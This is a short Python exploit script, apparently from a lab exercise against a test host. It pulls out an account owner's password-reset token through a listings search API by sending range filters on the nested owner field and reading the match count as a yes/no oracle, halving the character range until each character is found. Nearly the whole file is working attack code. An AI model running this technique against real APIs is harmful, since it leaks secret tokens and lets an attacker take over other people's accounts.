# The gated step on a JSON range filter: the first characters of one value of one record, by halving.
import hashlib, sys, time

import requests

known, most, sent = "", int(sys.argv[1]), 0


def matches(condition):
    global sent
    sent += 1
    answer = requests.post("http://l02-graph.invalid:4000/api/listings/search",
                           json={"where": {"title": "Test listing", "owner": {"resetToken": condition}}}, timeout=15)
    time.sleep(0.2)
    if answer.status_code != 200:
        sys.exit(f"stopped at {answer.status_code}")
    return answer.json()["count"] == 1


while len(known) < most and not matches({"equals": known}):
    low, high = 0x20, 0x7e
    while low < high:
        middle = (low + high) // 2
        if matches({"gte": known + chr(low), "lt": known + chr(middle + 1)}):
            high = middle
        else:
            low = middle + 1
    known += chr(low)
print(len(known), sent, hashlib.sha256(known.encode()).hexdigest()[:8])
